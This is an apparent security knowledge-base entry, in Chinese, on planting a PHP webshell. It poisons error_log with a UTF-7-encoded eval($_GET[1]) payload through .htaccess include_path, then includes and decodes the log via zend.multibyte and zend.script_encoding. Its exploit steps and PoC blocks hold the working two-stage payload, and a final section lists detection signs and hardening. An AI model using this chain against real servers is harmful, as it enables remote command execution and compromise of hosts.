---
id: web-php-file-inclusion-error-log-utf7-include-execute
title: error_log 写马被 html_errors 挡时的 UTF-7 绕过：报错把 +ADw?php 形式载荷写入日志，include_path 指向该目录并以 zend.multibyte + zend.script_encoding=UTF-7 包含解码执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: error-log-utf7-encoded-webshell-include
tags:
- php
- htaccess
- error-log
- utf-7
- file-inclusion
- zend-multibyte
- webshell
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1276
  verified_at: '2026-12-14T22:56:52+08:00'
  notes: 已对照原文核对：.htaccess 生效（官方 php-apache 镜像 docker-php.conf 默认开启）、# \ 续行注释服务端追加尾行、error_log /tmp/fl3g.php 配合 include_path 触发 include_once(fl3g.php) 缺失报错写入 UTF-7 载荷（+ADw?php eval($_GET[1])+ADs +AF8AXw-halt+AF8-compiler()+ADs）、第二阶段 include_path=/tmp + zend.multibyte 1 + zend.script_encoding UTF-7 包含解码执行，payload 与原文一致；原文未给受影响版本区间，未设 affected_versions；frontmatter 无 sources/source_url；未验证点：未实机复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-error-log-utf7-include-execute/
draft: false
kb_aliases:
- UTF-7 error_log 写马
- zend.script_encoding HTML 绕过
- include_path 日志包含
- html_errors 绕过
- +ADw?php 写shell
- UTF-7 编码日志投毒
---

## 一句话结论

当能写 `.htaccess`（mod_php 且 AllowOverride 允许）且代码中存在 `include` 时，若 `html_errors` 开启导致错误日志里的 `<?php` 被转成 HTML 实体、无法直接投毒成马，可把完整 shell 写成 UTF-7 形式（`<?php` → `+ADw?php`，`;` → `+ADs`），payload 经 `include_path` 的值出现在"包含失败"报错里并落进 `error_log`；随后把 `include_path` 指向日志目录并设置 `zend.multibyte 1`、`zend.script_encoding "UTF-7"`，PHP 按 UTF-7 解码日志文件，还原出 `<?php` 正常执行。

## 原理

- **error_log + include_path 写文件**：`php_value error_log /tmp/fl3g.php` 把 PHP 错误日志重定向到指定文件；`include_path` 的值会原样出现在"包含文件失败"的错误消息里。把 payload 设为 `include_path`，再让代码去 `include_once("fl3g.php")`，PHP 以 `<include_path>/fl3g.php` 查找失败，报错文本携带整段 payload 写入日志文件，完成"在指定目录写指定文件名"。
- **html_errors 的障碍**：`html_errors` 开启时错误消息以 HTML 转义输出，`<` `>` 变成 `&lt;` `&gt;`，日志里落成 `&lt;?php` 无法执行。这正是普通 error_log 投毒常要求先 `html_errors=Off` 的原因。
- **UTF-7 编码绕过**：UTF-7 用 `+ADw` 表示 `<`、`+ADs` 表示 `;` 等，整个 payload 字节流里不出现尖括号，HTML 转义对它是无害的；日志文件里保存的是 ASCII 形式的 UTF-7 文本。`<?php eval($_GET[1]); __halt_compiler();` 编码后形如 `+ADw?php eval($_GET[1])+ADs +AF8AXw-halt+AF8-compiler()+ADs`。
- **解码执行**：第二阶段把 `include_path` 改为日志所在目录（如 `/tmp`），并设置 `zend.multibyte 1` 与 `zend.script_encoding "UTF-7"`；PHP 读取该日志文件时按 UTF-7 解码，`+ADw?php ... +ADs` 还原为 `<?php ...;`，eval 执行；`__halt_compiler()` 让日志后半段的错误文本不再被当作 PHP 代码解析，避免语法错误。
- 两个阶段都用 `.htaccess` 的 `php_value` 完成，因此前提是目标为 Apache + mod_php 且 `.htaccess` 生效（如官方 php-apache 镜像在 `/etc/apache2/conf-enabled/docker-php.conf` 中默认开启 htaccess）。

## 触发条件

- 目标为 Apache + mod_php，`.htaccess` 默认生效（AllowOverride 未被收紧），攻击者可控制上传/写入 `.htaccess` 内容。
- 应用存在 `include`/`include_once` 且文件名固定（如 `fl3g.php`）不存在或可控，可用 `include_path` 制造包含失败报错。
- `error_log`、`include_path`、`zend.multibyte`、`zend.script_encoding` 未被 `php_admin_value` 锁定。
- 日志目标目录（如 `/tmp`）对 Web 进程可写。

## 利用步骤

1. 写入第一步 `.htaccess`：把 `error_log` 指向 `/tmp/fl3g.php`，`include_path` 设为 UTF-7 编码的 shell；行尾用 `# \` 处理服务端可能追加的尾行（把下一物理行并入注释）。

```
php_value error_log /tmp/fl3g.php
php_value error_reporting 32767
php_value include_path "+ADw?php eval($_GET[1])+ADs +AF8AXw-halt+AF8-compiler()+ADs" # \
```

2. 访问页面触发 `include_once("fl3g.php")` 失败，payload 随报错写入 `/tmp/fl3g.php`（此时日志文件中是 UTF-7 文本，不含可执行 `<?php` 字节）。
3. 写入第二步 `.htaccess`：把 `include_path` 改为 `/tmp`，开启多字节与 UTF-7 脚本编码。

```
php_value include_path "/tmp"
php_value zend.multibyte 1
php_value zend.script_encoding "UTF-7"
```

4. 再次访问页面，`include_once("fl3g.php")` 命中 `/tmp/fl3g.php`，PHP 按 UTF-7 解码执行其中的 `<?php eval($_GET[1]);`，用 `?1=system('id')` 一类参数执行命令。

## PoC

```apache
# 第一步：把 UTF-7 编码的 shell 经报错写入 /tmp/fl3g.php
php_value error_log /tmp/fl3g.php
php_value error_reporting 32767
php_value include_path "+ADw?php eval($_GET[1])+ADs +AF8AXw-halt+AF8-compiler()+ADs" # \
```

```apache
# 第二步：从 /tmp 包含日志文件并按 UTF-7 解码执行
php_value include_path "/tmp"
php_value zend.multibyte 1
php_value zend.script_encoding "UTF-7"
```

ASCII 到 UTF-7 的关键映射：`<?php` → `+ADw?php`，`;` → `+ADs`，`__halt_compiler` → `+AF8AXw-halt+AF8-compiler`。可用任意 UTF-7 编码器生成完整 shell。

## 变体与关联

- 若可关闭 `html_errors`（`php_value html_errors 0`），可直接明文写 `<?php`，无需 UTF-7；UTF-7 是 html_errors 无法关闭或不想依赖时的替代编码。
- 触发报错的数据源可以是 `include_path`、`session.save_path` 等会回显进 Warning/Fatal 的配置项；Fatal 类错误会写日志但可能阻断当次请求，所以第二阶段要换成能正常包含的配置。
- 与普通"error_log 日志投毒"卡的区别：本卡不依赖 html_errors=Off，而是用 UTF-7 编码 + `zend.multibyte`/`zend.script_encoding` 在解码阶段还原代码，PoC 与前提不同。
- 同类的 `.htaccess` 内容变形（反斜杠续行拆词）见关联的 htaccess 续行绕过卡。

## 检测与防御

- 检测：`.htaccess` 中出现 `php_value error_log`、`include_path`、`zend.multibyte`、`zend.script_encoding` 等指令；日志目录出现内容形如 UTF-7（大量 `+ADw`/`+ADs`）的可疑文件；Web 进程向 `/tmp` 写 PHP 可解析内容。
- 防御：禁止上传/写入 `.htaccess`（AllowOverride None）；`php_admin_value` 锁定 `error_log`/`include_path`/`zend.multibyte`/`zend.script_encoding`；固定 `html_errors` 并关闭 `log_errors` 到可访问目录；`open_basedir` 限制包含路径；日志目录不可写。
- 边界：只要日志内容可按某种编码还原为 PHP 且能被 include，单靠 HTML 转义挡不住写马，需要对配置写入面和包含路径同时收紧。
